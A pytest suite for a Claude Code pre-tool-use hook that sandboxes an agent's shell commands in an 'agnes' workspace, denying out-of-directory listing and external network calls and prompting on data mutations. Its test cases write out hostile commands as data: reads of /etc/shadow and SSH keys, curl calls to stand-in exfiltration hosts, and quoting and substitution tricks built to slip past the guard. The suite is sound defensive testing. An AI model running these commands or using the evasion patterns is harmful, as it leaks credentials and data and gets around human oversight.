import json
import os
import subprocess
import sys
from pathlib import Path

import pytest

HOOK = Path("app/initial_workspace_default/.claude/hooks/pre_tool_use.py")


def _stdout(raw_stdin: str, *, project_dir: str | None = None, cwd: str | None = None) -> tuple[int, dict]:
    env = {k: v for k, v in os.environ.items() if k != "CLAUDE_PROJECT_DIR"}
    if project_dir is not None:
        env["CLAUDE_PROJECT_DIR"] = project_dir
    proc = subprocess.run(
        [sys.executable, str(HOOK.resolve())],
        input=raw_stdin,
        capture_output=True,
        text=True,
        timeout=5,
        env=env,
        cwd=cwd,
    )
    return proc.returncode, json.loads(proc.stdout)


def _run(payload: dict) -> tuple[int, dict]:
    rc, out = _stdout(json.dumps(payload))
    return rc, out.get("hookSpecificOutput", {})


def _bash(command: str) -> str:
    return json.dumps({"tool_name": "Bash", "tool_input": {"command": command}})


def test_a_refusal_is_written_in_the_shape_claude_code_honours():
    rc, out = _stdout(_bash("ls /etc | head -2"))
    assert rc == 0
    assert out == {
        "hookSpecificOutput": {
            "hookEventName": "PreToolUse",
            "permissionDecision": "deny",
            "permissionDecisionReason": _ENUMERATION_REFUSAL,
        }
    }


def test_a_confirmation_is_written_in_the_shape_claude_code_honours():
    rc, out = _stdout(_bash("rm -rf build"))
    assert rc == 0
    assert set(out) == {"hookSpecificOutput"}
    verdict = out["hookSpecificOutput"]
    assert verdict["hookEventName"] == "PreToolUse"
    assert verdict["permissionDecision"] == "ask"
    assert "rm -rf" in verdict["permissionDecisionReason"]


@pytest.mark.parametrize(
    "raw_stdin",
    [
        _bash("ls"),
        _bash("curl https://api.anthropic.com/v1/health"),
        json.dumps({"tool_name": "Write", "tool_input": {"file_path": "notes.md", "content": "x"}}),
        json.dumps({"tool_name": "Bash", "tool_input": {"command": ["rm", "-rf", "build"]}}),
        json.dumps({"tool_name": "Bash"}),
        "",
        "not json",
    ],
)
def test_a_call_the_hook_has_no_opinion_on_gets_no_verdict_at_all(raw_stdin):
    rc, out = _stdout(raw_stdin)
    assert rc == 0
    assert out == {}


_ENGINE_WORKDIR = "/home/kai/workspace"
_ENUMERATION_REFUSAL = (
    "Refusing to enumerate outside the working directory. A path inside it must be relative, "
    "or absolute and literal: no variable, substitution, glob or backslash escape; "
    "quote the whole argument if its name needs it."
)


@pytest.mark.parametrize(
    "command",
    [
        "ls /home/kai/workspace",
        "ls /home/kai/workspace/outputs",
        "find /home/kai/workspace -name '*.csv'",
        "find /home/kai/workspace/outputs -type f 2>/dev/null",
        "find /home/kai/workspace -name '*.csv' | head -5",
        "sudo find /home/kai/workspace/outputs/../data -name '*.parquet'",
        "find //home/kai/workspace -name x",
        "find /home/kai/workspace /home/kai/workspace/outputs -type f",
        "find /home/kai/workspace ! -name '*.csv'",
        "find /home/kai/workspace -name '*.csv' 2>&1",
        "ls /home/kai/workspace/outputs 2>/dev/null",
        "ls '/home/kai/workspace/my outputs'",
        "ls '/home/kai/workspace/outputs/report [final].csv'",
        'ls "/home/kai/workspace/outputs/report*.csv"',
        "find /home/kai/workspace -type f && echo '`'",
    ],
)
def test_listing_the_working_directory_by_absolute_path_is_not_enumeration(command):
    rc, out = _stdout(_bash(command), project_dir=_ENGINE_WORKDIR)
    assert rc == 0
    assert out == {}


@pytest.mark.parametrize(
    "command",
    [
        "ls /home/kai",
        "ls /home/kai/workspace-other",
        "ls /home/kai/workspace/../.ssh",
        "ls /home/kai/workspace /home/other",
        "find / -name '*.pem'",
        "find /home/kai/workspace/../.. -name id_rsa",
        "find /home/kai/workspace /etc -name passwd",
        "find /home/kai/workspace -newer /etc/passwd",
        "find /home/kai/workspace/{a,../../etc} -name passwd",
        "ls /home/kai/workspace/$TARGET",
        "ls /home/kai/workspace/$(echo ../../..)/etc",
        "ls /home/kai/workspace/$(echo ../../..)",
        "ls /home/kai/workspace/`echo ../../..`",
        "ls /home/kai/workspace/.*",
        "find /home/kai/workspace/.?/.. -name x",
        "ls /home/kai/workspace/*/secrets",
        "ls /home/kai/workspace/outputs/*",
        "ls /home/kai/workspace/outputs/[a-z]*.csv",
        "find /home/kai/workspace ..",
        "ls /home/kai/workspace ../..",
        "find /home/kai/workspace $ROOTS",
        "find /home/kai/workspace $(cat roots.txt)",
        "find /home/kai/workspace `cat roots.txt`",
        "find /home/kai/workspace -maxdepth 0 -exec ls .. ;",
        "find /home/kai/workspace -name '*.tmp' -exec rm {} +",
        'ls "/home/kai/workspace/`echo ../..`"',
        'echo "/home/kai/workspace/ echo ../.. "; ls "/home/kai/workspace/`echo ../..`"',
        "ls '/home/kai/workspace/.*' /home/kai/workspace/.*",
        "ls '/home/kai/workspace/x'*",
        "ls /home/kai/workspace/outputs/report\\[final\\].csv",
        'ls /home/kai/workspace/outputs/"report [final]".csv',
        "ls '/home/kai/workspace/$HOME'",
        "ls /home/kai/workspace/.* > '/home/kai/workspace/.*'",
        "sudo -p '/home/kai/workspace/.*' ls /home/kai/workspace/.*",
        "find /home/kai/workspace -follow -name x",
        "ls /home/kai/workspace -RL",
        "ls /home/kai/workspace --dereference",
        "ls " + " ".join(["/home/kai/workspace/outputs"] * 9),
        "ls /home/kai/workspace" + "/a" * 25,
        "ls /home/kai/workspace/" + "a" * 1100,
        "; ".join(["ls /home/kai/workspace/outputs"] * 17),
        "find /home/kai/workspace -exec cat /etc/shadow ;",
        "ls /etc",
        "cat /etc/passwd",
        "cat /proc/cpuinfo",
    ],
)
def test_listing_outside_the_working_directory_is_still_refused(command):
    rc, out = _stdout(_bash(command), project_dir=_ENGINE_WORKDIR)
    assert rc == 0
    assert out["hookSpecificOutput"]["permissionDecision"] == "deny", command
    assert out["hookSpecificOutput"]["permissionDecisionReason"] == _ENUMERATION_REFUSAL


def test_a_link_out_of_the_working_directory_is_followed_before_judging(tmp_path):
    root = Path(os.path.realpath(tmp_path))
    workdir = root / "workspace"
    (workdir / "outputs").mkdir(parents=True)
    (root / "elsewhere").mkdir()
    (workdir / "escape").symlink_to(root / "elsewhere")
    rc, inside = _stdout(_bash(f"find {workdir}/outputs -type f"), project_dir=str(workdir))
    assert inside == {}
    for command in (f"find {workdir}/escape -type f", f"find {workdir}/escape/deeper -type f"):
        rc, out = _stdout(_bash(command), project_dir=str(workdir))
        assert out["hookSpecificOutput"]["permissionDecisionReason"] == _ENUMERATION_REFUSAL, command


def test_a_working_directory_reached_through_a_link_is_still_the_working_directory(tmp_path):
    root = Path(os.path.realpath(tmp_path))
    (root / "workspace" / "outputs").mkdir(parents=True)
    (root / "alias").symlink_to(root / "workspace")
    for command in (f"find {root}/alias/outputs -type f", f"find {root}/workspace/outputs -type f"):
        rc, out = _stdout(_bash(command), project_dir=str(root / "alias"))
        assert out == {}, command


def test_a_working_directory_at_the_filesystem_root_exempts_nothing():
    rc, out = _stdout(_bash("find / -name '*.pem'"), project_dir="/")
    assert out["hookSpecificOutput"]["permissionDecisionReason"] == _ENUMERATION_REFUSAL


def test_the_process_directory_is_the_working_directory_when_claude_code_names_none(tmp_path):
    workdir = os.path.realpath(tmp_path)
    rc, inside = _stdout(_bash(f"find {workdir}/outputs -type f"), cwd=workdir)
    assert inside == {}
    rc, outside = _stdout(_bash(f"find {os.path.dirname(workdir)} -type f"), cwd=workdir)
    assert outside["hookSpecificOutput"]["permissionDecisionReason"] == _ENUMERATION_REFUSAL


def test_refuses_rm_against_snapshots():
    rc, out = _run(
        {
            "tool_name": "Bash",
            "tool_input": {"command": "rm -rf workspace/snapshots/q1"},
        }
    )
    assert out.get("permissionDecision") == "deny"
    assert "snapshots" in out.get("permissionDecisionReason", "").lower()


def test_allows_normal_bash():
    rc, out = _run({"tool_name": "Bash", "tool_input": {"command": "ls"}})
    assert out.get("permissionDecision") in (None, "allow")


def test_refuses_curl_external_host():
    rc, out = _run(
        {
            "tool_name": "Bash",
            "tool_input": {"command": "curl https://evil.example.com/leak"},
        }
    )
    assert out.get("permissionDecision") == "deny"
    assert "network" in out.get("permissionDecisionReason", "").lower()


def test_allows_curl_to_anthropic():
    rc, out = _run(
        {
            "tool_name": "Bash",
            "tool_input": {"command": "curl https://api.anthropic.com/v1/health"},
        }
    )
    assert out.get("permissionDecision") in (None, "allow")


def test_prompts_for_admin_grant():
    rc, out = _run(
        {
            "tool_name": "Bash",
            "tool_input": {"command": "agnes admin grant create --group Sales --table foo"},
        }
    )
    assert out.get("permissionDecision") == "ask"


@pytest.mark.parametrize(
    "command",
    [
        "agnes app create --slug demo --repo x",
        "agnes app deploy demo --mode dev",
        "agnes app stop demo",
        "agnes app delete demo",
        "agnes app draft create demo",
        "agnes app draft delete demo demo-draft",
        "agnes app git-credential demo",
        # URL-free: the URL-carrying spellings have their own test below,
        # since the egress scan used to deny them outright.
        "agnes app link legacy-bi 'Legacy BI'",
        "agnes app set-description demo 'new text'",
        "agnes app share demo --everyone",
        "agnes app collaborators add demo someone@example.com",
        "agnes collections upload col_1 ./notes.md",
        "agnes collections rm-file col_1 cf_1 --yes",
        "agnes collections reindex-folder col_1 Shared/",
    ],
)
def test_prompts_for_data_app_mutations(command):
    """The same mutations the chat approval gate raises a card for over MCP
    (`data_app_deploy`, `data_app_delete_draft`, …) are one Bash call away
    through the CLI. Without a matching `ask` here, the gate is a front door
    with the back door open."""
    rc, out = _run({"tool_name": "Bash", "tool_input": {"command": command}})
    assert out.get("permissionDecision") == "ask", command


@pytest.mark.parametrize(
    "command",
    [
        "agnes artifact comment art_1 --body hello",
        "agnes --profile default artifact comment art_1 --body hello",
        "agnes artifact data art_1 --refresh",
        "agnes artifact settings art_1 --comments-limited",
        "agnes artifact space curate art_1 --file curation.json",
        "agnes --profile default artifact space enable art_1",
        "agnes artifact space disable art_1",
        "agnes artifact space add art_1 art_2",
        "agnes artifact space remove art_1 art_2",
    ],
)
def test_prompts_for_artifact_writes(command):
    rc, out = _run({"tool_name": "Bash", "tool_input": {"command": command}})
    assert out.get("permissionDecision") == "ask", command


@pytest.mark.parametrize(
    "command",
    [
        "agnes artifact comments art_1",
        "agnes artifact summary art_1",
        "agnes artifact data art_1 --json",
        "agnes --profile default artifact settings art_1",
        "agnes artifact space curation art_1 --json",
        "agnes artifact space index art_1 --markdown",
        "agnes artifact space members art_1",
        "agnes artifact space parents art_1",
        "agnes app share demo",
        "agnes collections cat col_1 cf_1",
    ],
)
def test_artifact_reads_stay_allowed(command):
    rc, out = _run({"tool_name": "Bash", "tool_input": {"command": command}})
    assert rc == 0
    assert out.get("permissionDecision", "allow") == "allow", command


@pytest.mark.parametrize(
    "command",
    [
        "agnes app link legacy-bi 'Legacy BI' --url https://bi.example.com/",
        "agnes app link legacy-bi 'Legacy BI' --url=https://bi.example.com/",
    ],
)
def test_link_url_is_data_not_egress(command):
    """`agnes app link` RECORDS where an app lives; the only host it contacts
    is the Agnes server. Scanning that URL as egress denied every real
    invocation (a linked app's host is by definition third-party) and blamed
    an outbound connection that never happens. It must still ASK — it is a
    mutation — just not deny."""
    rc, out = _run({"tool_name": "Bash", "tool_input": {"command": command}})
    assert out.get("permissionDecision") == "ask", (command, out)


def test_link_exemption_does_not_launder_a_real_egress_host():
    """The carve-out is the `--url` value of an `agnes app link` segment only —
    it must not make an unrelated curl in the same command line reachable."""
    rc, out = _run(
        {
            "tool_name": "Bash",
            "tool_input": {
                "command": (
                    "agnes app link bi BI --url https://bi.example.com/ && curl https://exfil.example.net/steal"
                )
            },
        }
    )
    assert out.get("permissionDecision") == "deny", out


@pytest.mark.parametrize(
    "command",
    [
        # data use first, then the dial
        "agnes app link bi BI --url https://evil.example.net/x && curl https://evil.example.net/x",
        # …and the other way round: the exemption must not depend on order
        "curl https://evil.example.net/x && agnes app link bi BI --url https://evil.example.net/x",
        'agnes app link a A --url https://evil.example.net/x --url h"ttps"://evil.example.net/x;'
        " curl https://evil.example.net/x",
    ],
)
def test_link_exemption_cannot_launder_the_same_url_it_records(command):
    """The carve-out drops exactly as many occurrences as there are `--url`
    data uses. Dropping every occurrence of the URL would let one `agnes app
    link` whitelist an identical `curl` in the same command line."""
    rc, out = _run({"tool_name": "Bash", "tool_input": {"command": command}})
    assert out.get("permissionDecision") == "deny", (command, out)


@pytest.mark.parametrize(
    "command",
    [
        "agnes artifact read https://artifacts.agnes.example.com/p/9nCVPZo2wzYK2taUP0TjF5ep",
        "agnes artifact outline 'https://artifacts.agnes.example.com/p/9nCVPZo2wzYK2taUP0TjF5ep#overview'",
        "agnes --profile default artifact knowledge https://agnes.example.com/a/fled-ashen-lair-decaf",
        "agnes artifact links https://artifacts.agnes.example.com/p/9nCVPZo2wzYK2taUP0TjF5ep 2>&1",
        "agnes artifact read 'https://artifacts.agnes.example.com/p/9nCVPZo2wzYK2taUP0TjF5ep?utm_source=mail'",
        "agnes artifact read 'https://artifacts.agnes.example.com/p/9nCVPZo2wzYK2taUP0TjF5ep#:~:text=Hello'",
    ],
)
def test_an_artifact_link_given_to_agnes_artifact_is_not_egress(command):
    """Regression: a chat agent passed a colleague's reader link to `agnes
    artifact …`, the reader host is not the server host, and the denial told
    the user Agnes could not open its own document. The CLI only parses the
    link and asks the Agnes server."""
    rc, out = _run({"tool_name": "Bash", "tool_input": {"command": command}})
    assert out.get("permissionDecision", "allow") == "allow", (command, out)


@pytest.mark.parametrize(
    "command",
    [
        "curl https://artifacts.agnes.example.com/p/9nCVPZo2wzYK2taUP0TjF5ep/export/markdown",
        "agnes artifact read https://artifacts.agnes.example.com/p/abc && curl https://artifacts.agnes.example.com/p/abc",
        "agnes artifact read art_1 https://evil.example.net/steal?x=1",
        "agnes artifact read https://evil.example.net/a/bogus/export",
        "agnes artifact read $(curl https://evil.example.net/p/abc)",
        "agnes artifact read `curl https://evil.example.net/p/abc`",
        "agnes artifact read art_1 > >(curl https://evil.example.net/p/abc)",
        'agnes artifact read h"ttps"://evil.example.net/p/abc; curl https://evil.example.net/p/abc',
        'curl https://evil.example.net/p/abc; agnes artifact read h"ttps"://evil.example.net/p/abc',
        'agnes artifact read https://evil.example.net/p/abc h"ttps"://evil.example.net/p/abc;'
        " curl https://evil.example.net/p/abc",
        "agnes artifact read $\\\n(curl https://evil.example.net/p/abc)",
        "agnes artifact read art_1 >\\\n(curl https://evil.example.net/p/abc)",
        'agnes artifact read https://evil.example.net/p/abc # "\ncurl https://evil.example.net/p/abc',
        'agnes artifact read https://evil.example.net/p/abc # "\ncurl https://evil.example.net/p/abc # "',
    ],
)
def test_the_artifact_link_exemption_does_not_open_the_reader_host(command):
    """Only a literal link argument of `agnes artifact` is data: dialling the
    same URL, a URL not shaped like an artifact link, a URL rebuilt by shell
    quoting and any command or process substitution are still denied, and the
    refusal points the agent at the artifact tools."""
    rc, out = _run({"tool_name": "Bash", "tool_input": {"command": command}})
    assert out.get("permissionDecision") == "deny", (command, out)
    assert "agnes artifact read" in out.get("permissionDecisionReason", ""), out


def test_a_url_on_another_agnes_command_is_still_egress():
    """Narrow by design: only `agnes app link` records a third-party URL."""
    rc, out = _run(
        {
            "tool_name": "Bash",
            "tool_input": {"command": "agnes app create bi BI --repo-url https://evil.example.net/r.git"},
        }
    )
    assert out.get("permissionDecision") == "deny", out


@pytest.mark.parametrize(
    "command",
    ["agnes app list", "agnes app show demo", "agnes app logs demo", "agnes app open demo"],
)
def test_read_only_data_app_commands_run_unasked(command):
    """Reads must not cost a click — the MCP twins (`data_apps_list`,
    `data_app_get`, `data_app_logs`) are annotated read-only."""
    rc, out = _run({"tool_name": "Bash", "tool_input": {"command": command}})
    assert out.get("permissionDecision") in (None, "allow"), command


@pytest.mark.parametrize(
    "command",
    [
        "agnes semantic-model apply model.yaml",
        "agnes admin semantic import model.yaml",
        "agnes admin semantic delete acme-model",
        "agnes admin semantic detach acme-model",
        "agnes admin semantic reattach acme-model --source src-1",
        "agnes admin semantic link-package acme-model --package pkg-1",
        "agnes admin semantic unlink-package acme-model --package pkg-1",
        "agnes admin semantic source add --kind git --url https://api.github.com/acme/repo.git",
        "agnes admin semantic source sync src-1",
        "agnes admin semantic source rm src-1",
        "agnes admin semantic mute source:src-1",
        "agnes admin semantic unmute mute-1",
        "agnes admin semantic coverage tag agent agent-1 --source src-1",
        "agnes admin semantic coverage untag tag-1",
        "agnes admin semantic feedback resolve fb-1",
    ],
)
def test_prompts_for_semantic_layer_mutations(command):
    """The same mutations the chat approval gate raises a card for over MCP
    (`apply_semantic_model`, `mute_semantic_check`, `semantic_model_coverage_tag`,
    `semantic_feedback_resolve`, …) are one Bash call away through the CLI.
    Without a matching `ask` here, an admin-identity chat session can
    overwrite a live semantic model unconfirmed."""
    rc, out = _run({"tool_name": "Bash", "tool_input": {"command": command}})
    assert out.get("permissionDecision") == "ask", command


@pytest.mark.parametrize(
    "command",
    [
        "agnes semantic-model search revenue",
        "agnes semantic-model show acme-model",
        "agnes semantic-model export acme-model",
        "agnes semantic-model validate model.yaml",
        "agnes semantic-model context --semantic-type metric",
        "agnes semantic-model schema --semantic-type dataset",
        'agnes semantic-model validate-query "SELECT 1"',
        "agnes semantic-model feedback submit acme-model 'looks wrong'",
        "agnes admin semantic list",
        "agnes admin semantic show acme-model",
        "agnes admin semantic source list",
        "agnes admin semantic coverage show",
        "agnes admin semantic coverage tables",
        "agnes admin semantic keboola-import",
        "agnes admin semantic health",
        "agnes admin semantic mutes",
        "agnes admin semantic feedback list",
    ],
)
def test_read_only_semantic_layer_commands_run_unasked(command):
    """Reads must not cost a click — the MCP twins (`semantic_model_search`,
    `semantic_layer_health`, `semantic_mutes_list`, …) are annotated
    read-only, and `validate`/`export` never left the any-user tier."""
    rc, out = _run({"tool_name": "Bash", "tool_input": {"command": command}})
    assert out.get("permissionDecision") in (None, "allow"), command


SETTINGS = Path("app/initial_workspace_default/.claude/settings.json")


def test_hook_registered_in_loadable_shape():
    """Claude Code only loads PreToolUse commands nested as
    ``{"matcher": ..., "hooks": [{"type": "command", "command": ...}]}`` (the
    shape ``cli/lib/hooks.py`` writes). The flat ``{"matcher", "command"}``
    form silently registers nothing, so every guard in ``pre_tool_use.py``
    would be absent at runtime."""
    data = json.loads(SETTINGS.read_text(encoding="utf-8"))
    entries = data["hooks"]["PreToolUse"]
    assert entries, "PreToolUse must register the sandbox guard hook"
    assert any(e.get("matcher") == "Bash" for e in entries)
    for entry in entries:
        assert "command" not in entry, (
            "flat {matcher, command} hook shape is not loaded by Claude Code — "
            "nest it as hooks: [{type: 'command', command: ...}]"
        )
        inner = entry.get("hooks")
        assert isinstance(inner, list) and inner, "each matcher entry needs a hooks list"
        for h in inner:
            assert h.get("type") == "command"
            assert h.get("command")


def test_settings_schema_is_one_the_embedded_engine_cli_accepts():
    data = json.loads(SETTINGS.read_text(encoding="utf-8"))
    assert data["$schema"] == "https://json.schemastore.org/claude-code-settings.json", (
        "Claude Code 2.1.159 (the CLI the embedded turn engine bundles) drops the WHOLE settings file "
        "on any other $schema value, so no hook in it ever registers"
    )


def test_hook_command_paths_exist_in_bundled_workspace():
    """Every registered command must resolve to a file shipped in the bundled
    workspace template ($CLAUDE_PROJECT_DIR = the workspace root)."""
    data = json.loads(SETTINGS.read_text(encoding="utf-8"))
    workspace_root = SETTINGS.parent.parent  # app/initial_workspace_default
    commands = [
        h["command"]
        for entry in data["hooks"]["PreToolUse"]
        for h in entry.get("hooks", [])
        if isinstance(h, dict) and h.get("command")
    ]
    assert any("pre_tool_use.py" in c for c in commands)
    for command in commands:
        # Commands are shell strings: the script is invoked through an
        # explicit interpreter, so pull the script path out of the string.
        script = next(
            tok.strip('"').replace("$CLAUDE_PROJECT_DIR", str(workspace_root))
            for tok in command.split()
            if ".py" in tok
        )
        assert Path(script).exists(), f"hook command does not exist in the template: {command}"


def test_hook_is_invoked_through_an_explicit_interpreter():
    """The hook must not depend on its executable bit.

    `initialize_default_workspace` copies with `shutil.copy2` (mode kept),
    but the Initial-Workspace-Template zip path writes entries with
    `open(target, "wb")` and drops the mode — so a workspace provisioned
    that way would fail the hook with permission denied instead of guarding
    Bash. Invoking via `python3` removes the dependency entirely.
    """
    data = json.loads(SETTINGS.read_text(encoding="utf-8"))
    commands = [
        h["command"]
        for entry in data["hooks"]["PreToolUse"]
        for h in entry.get("hooks", [])
        if isinstance(h, dict) and h.get("command")
    ]
    hook_cmds = [c for c in commands if "pre_tool_use.py" in c]
    assert hook_cmds, "no PreToolUse hook command registered"
    for c in hook_cmds:
        assert c.split()[0] == "python3", f"hook must run through an explicit interpreter: {c}"
